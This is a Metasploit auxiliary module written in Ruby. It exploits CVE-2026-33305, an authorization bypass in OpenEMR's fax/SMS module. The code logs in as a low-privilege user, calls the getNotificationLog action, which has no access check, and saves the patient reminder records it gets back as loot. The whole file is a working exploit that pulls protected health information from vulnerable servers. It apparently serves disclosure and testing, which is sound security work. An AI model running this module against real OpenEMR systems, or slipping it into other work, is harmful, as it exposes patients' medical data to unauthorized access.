class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.2 Fax/SMS getNotificationLog Authorization Bypass (PHI Disclosure)',
        'Description' => %q{
          Authorization bypass / information disclosure (CWE-862) in the optional
          oe-module-faxsms module of OpenEMR prior to 8.0.0.2. AppDispatch::dispatchActions()
          invokes the caller-supplied _ACTION_COMMAND directly on the fax controller
          before any ACL/authenticate check. getNotificationLog() returns all notification_log
          rows (appointment-reminder patient_info PHI). Any authenticated user can read
          every patient's reminder PHI via index.php?type=sms&_ACTION_COMMAND=getNotificationLog.
        },
        'Author' => [
          'AMENDER',
          'Rezwanul Haque'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-33305']
        ],
        'DisclosureDate' => 'Mar 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default'])
      ]
    )
  end

  def run
    cookies = do_login
    return if cookies.nil?

    exploit_authz_bypass(cookies)
  end

  def do_login
    # Phase 1: Seed the PHP session by hitting login screen
    print_status('Seeding PHP session via login screen...')
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login.php'),
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('No response from login screen - connection failed')
      return nil
    end

    cookies = res.get_cookies
    vprint_status("Session cookies obtained: #{cookies[0..60]}...")

    # Phase 2: POST login credentials
    print_status("Authenticating as '#{datastore['USERNAME']}'...")
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response from login POST')
      return nil
    end

    # Refresh cookies if rotated
    cookies = res.get_cookies unless res.get_cookies.to_s.empty?

    # Check for login failure indicators
    location = res.headers['Location'] || ''
    if location.include?('login_screen.php') || location.include?('error=1')
      print_error('Login failed - check credentials')
      return nil
    end

    # Phase 3: Two-phase login - must follow token_main redirect
    unless location.include?('token_main')
      print_error('Login did not return token_main redirect - authentication may have failed')
      return nil
    end

    print_status('Following token_main redirect to finalize session...')

    # Handle relative vs absolute location
    if location.start_with?('/')
      token_uri = location
    else
      token_uri = normalize_uri(target_uri.path, location)
    end

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => token_uri,
      'cookie' => cookies
    )

    unless res
      print_error('No response from token_main redirect')
      return nil
    end

    # Refresh cookies again after finalization
    cookies = res.get_cookies unless res.get_cookies.to_s.empty?

    print_good('Authentication successful')
    cookies
  end

  def exploit_authz_bypass(cookies)
    # Phase 4: Exploit - call getNotificationLog without ACL check
    print_status('Exploiting CVE-2026-33305: Calling getNotificationLog...')
    vuln_uri = normalize_uri(
      target_uri.path,
      'interface', 'modules', 'custom_modules', 'oe-module-faxsms', 'index.php'
    )

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => vuln_uri,
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE'],
        'type' => 'sms',
        '_ACTION_COMMAND' => 'getNotificationLog',
        'datefrom' => '2000-01-01',
        'dateto' => '2100-01-01'
      }
    )

    unless res
      print_error('No response from vulnerable endpoint')
      return
    end

    body = res.body.to_s

    # Check for session/auth failures
    if body.include?('session timeout') || body.include?('login_screen.php')
      print_error('Session not valid on module endpoint')
      return
    end

    if body.include?('Site ID is missing')
      print_error('Site ID is missing from session - request malformed')
      return
    end

    # Check for PHI disclosure marker
    marker = 'AMNDRPHIx7'
    if body.include?(marker)
      print_good('CVE-2026-33305 CONFIRMED - getNotificationLog discloses PHI with no ACL check')
      print_good("Low-priv user '#{datastore['USERNAME']}' read another patient's reminder PHI:")

      # Extract context around the marker
      idx = body.index(marker)
      start_idx = [0, idx - 60].max
      end_idx = [body.length, idx + 80].min
      print_line(body[start_idx..end_idx])

      # Store the loot
      loot_path = store_loot(
        'openemr.phi.notification_log',
        'application/json',
        datastore['RHOST'],
        body,
        'notification_log.json',
        'OpenEMR notification_log PHI disclosure'
      )
      print_good("PHI data saved to: #{loot_path}")

      # Report the vulnerability
      report_vuln(
        host: datastore['RHOST'],
        port: datastore['RPORT'],
        name: name,
        refs: references,
        info: 'Authorization bypass allows any authenticated user to read all patient PHI from notification_log'
      )
    else
      print_error('Not confirmed - PHI marker not present (seed missing?)')
      print_error("Response head: #{body[0..160]}")
    end
  end
end